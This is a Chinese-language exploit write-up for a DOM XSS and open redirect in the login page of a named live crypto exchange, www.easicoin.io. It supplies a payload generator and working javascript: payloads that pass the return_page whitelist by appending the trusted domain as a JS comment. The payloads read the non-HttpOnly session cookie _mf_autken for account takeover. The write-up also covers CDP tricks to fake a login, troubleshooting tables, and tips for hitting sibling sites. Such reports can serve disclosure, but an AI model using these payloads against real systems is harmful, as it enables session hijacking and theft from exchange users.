# easicoin.io 登录页 return_page 白名单绕过 → javascript: 同源执行

## 一句话
`https://www.easicoin.io/login/en-US/login?return_page=<base64>` 的 `return_page` 经 base64 解码后，
只做「`startsWith("/")` **或** `includes(信任域子串)`」校验，然后直接 `window.location.href = 解码值`。
把 `//www.easicoin.io` 追加到 `javascript:` 载荷尾部（浏览器按 **JS 行注释** 处理）即可通过子串校验，
在 `www.easicoin.io` 源内执行任意 JS（登录响应无 CSP），读取前端写入的非 HttpOnly 会话 cookie `_mf_autken`
→ 已登录用户会话劫持 / 账户接管。同一参数天然保留 `//evil.com` 站外跳转（开放重定向/钓鱼）。

## 前置条件（缺一不成立）
1. **受害者处于已登录状态**：登录页的 `return_page` 处理器只在 `isLogin && userInfo` 就绪时（on-mount）执行，匿名不触发。
2. 复现**不需要真实凭据**：用 CDP `Fetch.enable` 拦截 `GET /mapi/user/private/v3/profile` 并 fulfill 一个 `code:0` 的用户对象即可把页面置为已登录。
3. 浏览器直连目标（`--no-proxy-server`），目标登录页无 `Content-Security-Policy`（实测仅 `x-xss-protection`/`server: cloudflare`）。
4. `return_page` 是 **base64**；query 里 `=` 必须写成 `%3D`。

## 根因（login_782-ba811df2d286fefb.js）
```js
n = e.split("?")[0];
r = n.startsWith("/") || trustDomains.some(x => n.includes(x));   // ← 子串 includes，不是域校验
window.location.href = e;                                        // ← sink，无协议白名单
```
- `javascript:...` 不以 `/` 开头 → 走 `includes(信任域)` 分支；
- 只要**任意位置**出现信任域子串就通过 → 把信任域写进 JS 注释里即可；
- 文件里同时可见 `_mf_autken`：`a=n.token; a&&i.cookie.set(f,r,{path:"/",domain:d,expires:7})`，`f=TOKEN_KEY="_mf_autken"`；
  axios 拦截器从该 cookie 读取并注入 `auth_token` 头 → 读 `document.cookie` 即等价拿到 API 会话。

## 静态判据（30 秒，换同族站先做这步）
```bash
H=https://<host>
curl -sk --noproxy '*' -A "$UA" "$H/login/en-US/login?return_page=L2VuLVVTL3RyYWRlL3VzZHQvQlRDVVNEVA%3D%3D" -o login.html
# 取页面引用的 app/route chunk，然后在本地 grep：
grep -nE 'return_page|startsWith\("/"\)|includes\(|location\.href=' <chunk>.js
```
命中形态：`split("?")[0]` + `startsWith("/")` + `includes(` + `location.href=` 相邻出现，且**没有** `new URL(...).origin===`、协议白名单、`/^javascript:/i` 过滤。

## Step 1 · 造载荷
```bash
# 读 cookie + localStorage 的取证变体（首尾都不要空格）
python3 - <<'PY'
import base64
js = ("javascript:void(document.title='XSSOK_'+location.origin+'|'+document.cookie+'|'"
      "+localStorage.getItem('auth_token')+'|'+localStorage.getItem('LANG_KEY'))//www.easicoin.io")
print(base64.b64encode(js.encode()).decode())
PY
```
关键点：**尾部 `//www.easicoin.io` 不能省**。它是 JS 行注释，既满足 `includes(信任域)`，又不影响脚本执行。
等价的插入 DOM 变体：
```js
javascript:(function(){
  document.title='XSSOK_'+location.origin+'|'+document.cookie;
  document.body.insertAdjacentHTML('afterbegin',
    '<div id=xss_poc style="position:fixed;z-index:99999;top:0;left:0;background:red;color:#fff;padding:8px">'+
    'DOM-XSS return_page origin='+location.origin+'</div>');
})()//www.easicoin.io
```

## Step 2 · 模拟已登录（无真实账号）
Chrome headless/new + 原始 CDP：
```
Fetch.enable  patterns=[{urlPattern:'*user/private/v3/profile*', requestStage:'Request'}]
# 事件 Fetch.requestPaused 命中 GET /mapi/user/private/v3/profile 时：
Fetch.fulfillRequest  requestId=<id>  responseCode=200  responseHeaders=[{name:'Content-Type',value:'application/json'}]
  body(base64)= {"code":0,"data":{"id":123456,"email":"poc@example.com","vague_email":"p***@example.com","username":"pocuser"},"message":"success"}
```
随后 `isLogin=true`、`userInfo` 就绪，登录页 on-mount 执行 `return_page` 处理器。

## Step 3 · 触发
```
GET https://www.easicoin.io/login/en-US/login?return_page=<URL 编码后的 base64>
Host: www.easicoin.io
```
实测（Chrome 159.0.8154.6 headless=new）：
- `document.title` → `XSSOK_https://www.easicoin.io|poc_marker=COOKIE123|MARKER_TOKEN_123|en-US`
  （`COOKIE123` / `MARKER_TOKEN_123` 是验证时自种的测试标记，非真实凭据）；
- `location.origin` → `https://www.easicoin.io`，URL 仍停在登录页（说明是脚本执行而非跳转）；
- IIFE 变体出现 `#xss_poc` 红色 banner，文本 `DOM-XSS return_page origin=https://www.easicoin.io`。

## 判据矩阵（实测）
| 输入（解码后） | 结果 | 说明 |
|---|---|---|
| `javascript:...(读 cookie)...//www.easicoin.io` | **执行**，title/origin/DOM 全部符合预期 | 正例，子串白名单被注释绕过 |
| `javascript:document.title='PLAINEXEC'`（无信任域串） | 不执行，回落 `/en-US/trade/usdt/BTCUSDT` | 阴性对照：只靠裸 `javascript:` 过不了 |
| `//example.com` | `final_url=https://example.com/`（title `Example Domain`） | 同机制保留开放重定向 |
| `/en-US/trade/usdt/BTCUSDT` | 停在同源该路径 | 合法路径对照 |
| 同一载荷、匿名会话（不伪造 profile） | 无执行，title 保持默认 | 证明门控是登录态，不是纯反射 |
| `JavaScript:` / `java\t script:` / `java\n script:` | 均执行 | 浏览器 scheme 解析剥离控制字符 |
| `data:text/html,...` 顶层导航 | Chrome 阻断 | 用 `javascript:`，别用 data: |

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| title 不变、URL 变成 `/en-US/trade/usdt/BTCUSDT` | 载荷尾部漏了 `//www.easicoin.io`（或信任域写错），白名单拒绝后回落默认页 |
| 完全无执行、title 是站点默认值 | 页面未进入已登录态：profile 拦截没命中 / 未 fulfill code 0 / 用匿名会话直接测 |
| 参数被截断 / 服务端 400 | base64 里的 `=`、`+`、`/` 没做 URL 编码 |
| 脚本语法错误 | 解码后的值里带了裸 `?`（校验只看 `split("?")[0]`，但 href 收完整串）或换行；用单行 `void(...)` 形态最稳 |
| 跳走而不是执行 | 用的是 `//evil.com` 之类非 `javascript:` 值，那是开放重定向路径 |

## 影响
- **账户接管**：`_mf_autken` 由前端 JS 写入（`path=/; domain=..; expires=7`，**非 HttpOnly**），
  `document.cookie` 可读；该值即 API 的 `auth_token` → 外带后可直接接管已登录用户会话。
- **开放重定向/钓鱼**：同一 `return_page` 接受 `//任意域`，可用于品牌域钓鱼跳转。
- 需要诱导已登录用户点开构造好的登录页链接（登录页本身是用户日常会访问的入口），属需登录态前置的 DOM XSS，而非零交互反射。

## 指纹 / 扩面提示
同类交易所前端常见同构写法：`return_page` / `redirect` / `return` / `redirectUrl` 参数 + `includes(白名单域)` 子串校验 + `location.href=` 直赋。
遇到就试三种尾部：`//<信任域>`、`/*<信任域>*/`、`?<信任域>`（第三种利用 `split("?")[0]` 只看前半段的差异，本目标未单独验证）。